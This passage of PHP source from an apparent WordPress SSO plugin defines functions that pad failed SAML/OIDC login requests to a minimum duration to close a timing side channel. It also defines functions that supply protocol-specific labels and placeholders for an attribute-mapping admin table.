 * @since 2.7.0
 *
 * @param float      $started  microtime( true ) captured when the request began.
 * @param int        $floor_ms The minimum duration in milliseconds; 0 or less disables.
 * @param float|null $now      Current microtime; injectable for tests. Defaults to now.
 *
 * @return int Microseconds still owed, 0 when nothing is.
 */
function oasso_min_duration_remaining_us( float $started, int $floor_ms, ?float $now = null ): int {
	if ( $floor_ms <= 0 ) {
		return 0;
	}

	$now     = ( null === $now ) ? microtime( true ) : $now;
	$elapsed = $now - $started;

	// A clock that jumped backwards must not buy the caller a longer sleep, so
	// negative elapsed time counts as none elapsed.
	if ( $elapsed < 0 ) {
		$elapsed = 0.0;
	}

	$floor_us     = $floor_ms * 1000;
	$remaining_us = (int) round( $floor_us - ( $elapsed * 1000000 ) );

	if ( $remaining_us <= 0 ) {
		return 0;
	}

	// Bounded by the floor itself: whatever the clock does, a failed request can
	// never hold a PHP worker for longer than the operator configured.
	return min( $remaining_us, $floor_us );
}

/**
 * Sleep out the remainder of a minimum failure duration.
 *
 * Used on the ACS failure exits so that a fast rejection (bad padding) and a slow
 * one (successful decrypt, failed signature) are indistinguishable by duration.
 * Without this, uniform error messages alone still leave a timing oracle on the
 * RSA key-unwrap path, where the single-use session key gives no protection.
 *
 * @since 2.7.0
 *
 * @param float $started  microtime( true ) captured when the request began.
 * @param int   $floor_ms The minimum duration in milliseconds; 0 disables.
 *
 * @return void
 */
function oasso_enforce_min_duration( float $started, int $floor_ms ): void {
	$remaining_us = oasso_min_duration_remaining_us( $started, $floor_ms );

	if ( $remaining_us > 0 ) {
		usleep( $remaining_us );
	}
}

/*
|--------------------------------------------------------------------------
| Attribute Mapping Copy
|--------------------------------------------------------------------------
*/

/**
 * Column header for the Attribute Mapping table's first column.
 *
 * SAML calls this concept an "attribute"; OpenID Connect calls the same
 * concept a "claim". Attribute_Mapper's rule shape (the `saml_attr` key in
 * every mapping rule) is identical for both protocols — a claim name is
 * simply mapped where a SAML attribute name would be — so only this label
 * needs to track which protocol the IdP actually uses. Pulled out as a
 * standalone function, rather than left as an inline ternary in the view,
 * so it can be unit-tested without rendering admin markup.
 *
 * @since 3.0.0
 *
 * @param string $protocol 'saml' or 'oidc'. Anything else is treated as 'saml'.
 *
 * @return string Translated column label.
 */
function oasso_attr_mapping_column_label( string $protocol ): string {
	return 'oidc' === $protocol
		? __( 'Claim', 'open-access-sso' )
		: __( 'SAML Attribute', 'open-access-sso' );
}

/**
 * Placeholder text for a free-typed attribute/claim name field.
 *
 * The SAML example is a real ADFS claim-type URI — a reasonable example
 * because SAML attribute names are often exactly this verbose. Showing an
 * OIDC administrator that same URI would mislead rather than help: OIDC
 * claim names are short, bare tokens (`email`, `groups`, ...).
 *
 * @since 3.0.0
 *
 * @param string $protocol 'saml' or 'oidc'. Anything else is treated as 'saml'.
 *
 * @return string Translated placeholder text.
 */
function oasso_attr_mapping_custom_placeholder( string $protocol ): string {
	return 'oidc' === $protocol
		? __( 'e.g. groups', 'open-access-sso' )
		: __( 'e.g. http://schemas.xmlsoap.org/ws/2005/05/identity/claims/emailaddress', 'open-access-sso' );
}
